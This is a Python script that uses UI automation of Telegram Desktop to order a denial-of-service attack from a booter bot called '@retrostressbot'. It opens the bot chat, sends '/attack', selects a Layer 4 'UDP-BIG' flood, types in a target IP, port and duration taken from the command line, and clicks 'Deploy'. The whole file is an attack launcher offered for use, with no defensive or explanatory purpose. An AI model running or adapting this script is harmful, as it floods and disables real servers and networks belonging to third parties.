#!/usr/bin/env python3
"""
Telegram Desktop Attack Automation for @retrostressbot
Tries pinned bot first, then falls back to search.
Usage: python bg.py <IP> <PORT> <DURATION>
"""

import sys
import time
import subprocess
import os
import uiautomation as auto

# ========== CONFIGURATION ==========
BOT_USERNAME = "@retrostressbot"
BOT_DISPLAY_NAME = "Retrostrss | Bot"   # Change if different in your chat list
# ====================================

def find_telegram_exe():
    possible_paths = [
        r"C:\Users\Administrator\AppData\Roaming\Telegram.exe",
        r"C:\Users\Administrator\AppData\Roaming\Telegram Desktop\Telegram.exe",
        os.path.expandvars(r"%USERPROFILE%\AppData\Roaming\Telegram.exe"),
        os.path.expandvars(r"%USERPROFILE%\AppData\Roaming\Telegram Desktop\Telegram.exe"),
        r"C:\Program Files\Telegram Desktop\Telegram.exe"
    ]
    for path in possible_paths:
        if os.path.exists(path):
            return path
    return None

TELEGRAM_PATH = find_telegram_exe()
if not TELEGRAM_PATH:
    print("❌ Telegram.exe not found.")
    sys.exit(1)

def get_telegram_window():
    window = auto.WindowControl(Name="Telegram", ClassName="TgMainWindow", searchDepth=1)
    if window.Exists(maxSearchSeconds=2):
        return window
    for w in auto.GetRootControl().GetChildren():
        if w.ControlType == auto.ControlType.WindowControl and "Telegram" in w.Name:
            return w
    return None

def open_telegram():
    window = get_telegram_window()
    if window:
        window.SetActive()
        return window
    subprocess.Popen([TELEGRAM_PATH])
    for i in range(15):
        time.sleep(1)
        window = get_telegram_window()
        if window:
            window.SetActive()
            return window
    return None

def click_on_pinned_bot():
    """Try to click the bot in the chat list (pinned or not)."""
    print(f"[+] Looking for bot '{BOT_DISPLAY_NAME}' in chat list...")
    bot_item = auto.ListItemControl(Name=BOT_DISPLAY_NAME, searchDepth=5)
    if bot_item.Exists():
        bot_item.Click()
        time.sleep(2)
        print("   ✓ Bot chat opened (via chat list)")
        return True
    # Partial match
    for item in auto.ListItemControl(searchDepth=5).GetChildren():
        if item.Name and BOT_DISPLAY_NAME.lower() in item.Name.lower():
            item.Click()
            time.sleep(2)
            print(f"   ✓ Bot chat opened (matched '{item.Name}')")
            return True
    return False

def search_bot(window, bot_name):
    """Fallback: Ctrl+F search."""
    print(f"[+] Searching for {bot_name}...")
    window.SendKeys("^f")
    time.sleep(1.5)
    window.SendKeys(bot_name)
    time.sleep(1)
    window.SendKeys("{ENTER}")
    time.sleep(2)
    return True

def click_button_by_text(button_text, timeout=5):
    start = time.time()
    while time.time() - start < timeout:
        btn = auto.ButtonControl(Name=button_text, searchDepth=4)
        if btn.Exists():
            btn.Click()
            print(f"   ✓ Clicked '{button_text}'")
            time.sleep(0.5)
            return True
        all_btns = auto.ButtonControl(searchDepth=4)
        if all_btns.Exists():
            for btn in all_btns.GetChildren():
                if btn.Name and button_text.lower() in btn.Name.lower():
                    btn.Click()
                    print(f"   ✓ Clicked '{btn.Name}'")
                    time.sleep(0.5)
                    return True
        time.sleep(0.3)
    print(f"   ⚠️ Button '{button_text}' not found")
    return False

def send_text_input(text):
    msg_input = auto.EditControl(searchDepth=4)
    if not msg_input.Exists():
        msg_input = auto.TextControl(searchDepth=4)
    msg_input.Click()
    time.sleep(0.3)
    msg_input.SendKeys(text)
    time.sleep(0.5)
    msg_input.SendKeys("{ENTER}")
    time.sleep(1.5)

def send_attack(ip, port, duration):
    print("[+] Sending /attack...")
    send_text_input("/attack")
    time.sleep(3)

    click_button_by_text("Layer 4")
    time.sleep(2)
    click_button_by_text("UDP")
    time.sleep(2)
    click_button_by_text("UDP-BIG")
    time.sleep(2)
    send_text_input(ip)
    send_text_input(port)
    send_text_input(duration)
    time.sleep(2)
    click_button_by_text("1x")
    time.sleep(2)
    click_button_by_text("Deploy")
    print("\n✅ Attack command sent!\n")

def main():
    if len(sys.argv) != 4:
        print("Usage: python bg.py <IP> <PORT> <DURATION>")
        sys.exit(1)

    ip, port, duration = sys.argv[1], sys.argv[2], sys.argv[3]
    print(f"[+] Target: {ip}:{port} for {duration} seconds")

    window = open_telegram()
    if not window:
        print("❌ Could not open Telegram.")
        sys.exit(1)

    # First try to open bot from chat list (pinned or any position)
    if not click_on_pinned_bot():
        print("   Bot not found in chat list, falling back to search...")
        if not search_bot(window, BOT_USERNAME):
            print("❌ Could not open bot chat.")
            sys.exit(1)

    send_attack(ip, port, duration)
    print("[+] Attack complete.")

if __name__ == "__main__":
    main()